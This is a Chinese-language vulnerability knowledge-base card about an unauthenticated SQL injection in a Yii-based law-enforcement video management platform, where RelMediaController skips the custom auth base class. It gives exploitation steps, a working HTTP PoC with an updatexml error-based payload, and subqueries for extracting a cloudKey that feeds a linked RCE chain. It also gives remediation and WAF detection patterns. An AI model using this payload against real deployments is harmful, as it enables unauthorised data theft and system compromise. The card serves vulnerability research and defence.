---
id: web-generic-sqli-yii-relmedia-findbyid-controller-inheritance-unauth-error-injection
title: 执法视音频综合管理平台前台 SQL 注入：RelMediaController 直接继承 Yii CController 绕过自定义鉴权基类，id 参数拼接 CDbCommand 报错注入
type: scenario
domain: web
path: web/generic/sqli
technique: yii-relmedia-findbyid-createcommand-controller-inheritance-unauth-error-sqli
tags:
- php
- yii
- sqli
- error-based
- updatexml
- auth-bypass
- createcommand
- unauth
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1172
  verified_at: '2026-12-13T16:44:36+08:00'
  notes: '已对照原文全文与2张图核对：RelMediaController extends CController 绕过 UController::accessRules、$_POST[id] 拼接三段 createCommand SQL、updatexml 报错注入与 Burp 截图回显（CDbCommand 无法执行 SQL 语句/SQLSTATE[HY000] General error: 1105/XPATH syntax error ~root@127.0.0.1，Content-Length 46）完全一致；PoC 与截图一致；该注入可为 Third/TimeSyn 读取 sys_config.cloudKey 的关联已在卡内。未复现。'
url: /docs/web/generic/sqli/web-generic-sqli-yii-relmedia-findbyid-controller-inheritance-unauth-error-injection/
draft: false
kb_aliases:
- 执法视音频综合管理平台 SQL 注入
- RelMedia/FindById 注入
- Yii createCommand 拼接注入
- 直接继承 CController 绕过鉴权
- updatexml 报错注入
---

## 一句话结论

该 Yii 应用的鉴权由自定义基类 `UController::accessRules()` 统一实现，但 `RelMediaController` 直接继承 Yii 的 `CController`，完全绕过了这层鉴权；其 `actionFindById()` 把 `$_POST["id"]` 原样拼进三条 `Yii::app()->db->createCommand($sql)->queryRow()` 查询，应用又开启了报错回显，未登录即可用 `updatexml` 报错注入读取任意数据库内容（例如 RCE 所需的 `sys_config.cloudKey`）。

## 原理

- **鉴权链被继承关系绕过**：控制器继承结构为 `UController extends CController`、`Controller extends UController`，鉴权规则写在 `UController::accessRules()`；只有继承 `Controller`（即 `UController`）的控制器才会应用这些规则。`RelMediaController extends CController` 跳过了 `UController`，Yii 不会为它安装该访问控制，路由 `index.php?r=RelMedia/FindById` 匿名可达。
- **注入点**：`actionFindById()` 中 `$id = $_POST["id"]` 未做任何类型/转义处理，被直接拼进三段 SQL：
  `... and a.id=<id>`、`... where a.id><id>`、`... where a.id<<id>`，再交给 `Yii::app()->db->createCommand($sql)->queryRow()` 执行。
- **为什么报错注入可行**：Yii 的数据库异常（`CDbCommand` 抛出的 `CDbException`）在调试/错误显示开启时会把完整 SQL 与 MySQL 报错渲染到页面；`updatexml(1,concat(0x7e,user()),1)` 使 MySQL 在 XPath 报错信息中带回表达式结果（`XPATH syntax error: '~root@127.0.0.1'`），无需联合查询或盲注即可快速取数。
- **危害放大**：该注入无需认证，且可读取 `sys_config` 表中的 `cloudKey`，为同产品的未授权命令注入 RCE（`Third/TimeSyn`）补齐前提条件；也可继续读取用户、媒体等业务数据。

## 触发条件

- 目标为该系统（Yii 框架，PHP），`RelMediaController` 直接继承 `CController` 且未被其它鉴权过滤器覆盖。
- 应用开启错误回显（Yii debug 或 `display_errors`），使 `CDbException` 的 SQL 与 MySQL 报错可见；若关闭回显，可改用布尔/时间盲注。
- `id` 参数可 POST 提交并经 `index.php?r=RelMedia/FindById` 路由到达。
- 数据库为 MySQL（`updatexml` 报错注入依赖 XML 函数）。

## 利用步骤

1. 直接 POST 访问 `http://target/index.php?r=RelMedia/FindById`，不带任何 Cookie/会话也可命中（控制器绕过鉴权基类）。
2. 提交 `id=1 and updatexml(1,concat(0x7e,user()),1)-- `，响应中 Yii 错误页回显 `CDbCommand 无法执行 SQL 语句`，MySQL 报错包含 `XPATH syntax error: '~root@127.0.0.1'`。
3. 将 `user()` 替换为 `database()`、`version()`、子查询 `(select value from sys_config where item='cloudKey')` 等逐项取数；注意 `concat(0x7e, ...)` 的结果长度受 XPath 报错长度限制，可用 `substr` 分段。
4. 用取得的 `cloudKey` 继续利用同产品的未授权命令注入（见关联卡）。
5. 若错误回显被关闭，改用 `and sleep(n)` 或布尔真/假对比做盲注。

## PoC

```http
POST /index.php?r=RelMedia/FindById HTTP/1.1
Host: target
Accept: */*
X-Requested-With: XMLHttpRequest
Content-Type: application/x-www-form-urlencoded
Content-Length: 46

id=1+and+updatexml(1,concat(0x7e,user()),1)--+
```

响应中的关键回显（原文截图）：

```text
CDbCommand 无法执行 SQL 语句: SQLSTATE[HY000]: General error: 1105
XPATH syntax error: '~root@127.0.0.1'
The SQL statement executed was: select a.*,b.full_name,c.name group_name
from `media` a,`user` b,`group` c
where a.police_number=b.police_number and b.group_id=c.id and a.id=1 and updatexml(1,concat(0x7e,user()),1)--
```

## 变体与关联

- **鉴权绕过面**：同一应用中凡直接继承 `CController` 的控制器（不受 `UController::accessRules` 约束）都应作为未授权攻击面审计；`accessRules` 中 `users => ["*"]` 放行的控制器同样匿名可达。
- **注入变体**：三个查询共用同一 `$id`，注入可放在任意位置；错误回显关闭时改用时间盲注或布尔盲注。
- **关联**：[[web-php-rce-yii-av-platform-third-timesyn-cloudkey-0x0-command-injection]]——本注入用于读取该链所需的 `cloudKey`；[[web-generic-auth-yii-baseapi-controller-options-method-auth-bypass]]——另一类 Yii 鉴权基类配置缺陷（OPTIONS 方法跳过认证），与本卡的“继承关系绕过”同属 Yii 访问控制设计问题。

## 检测与防御

- **鉴权**：不要在 `UController::accessRules()` 这一层实现鉴权后依赖业务代码自觉继承；应使用 Yii 的 `behaviors()`/全局过滤器或入口级统一权限中间件，对每个控制器强制生效；把直接继承 `CController` 的控制器纳入同一鉴权体系并逐个审计。
- **SQL**：使用参数化查询（`createCommand($sql, $params)` 绑定 `:id`）或 ActiveRecord/QueryBuilder；`id` 强制 `intval`/类型校验。
- **错误处理**：生产环境关闭 `display_errors` 与 Yii debug 模式，统一异常页不返回 SQL 与数据库报错。
- **检测**：WAF 关注 `id` 参数中的 `updatexml`、`extractvalue`、`sleep(`、`union select`、`--` 等特征；审计日志中 `r=RelMedia/FindById` 且响应出现 SQL 报错的请求；数据库账号最小权限。
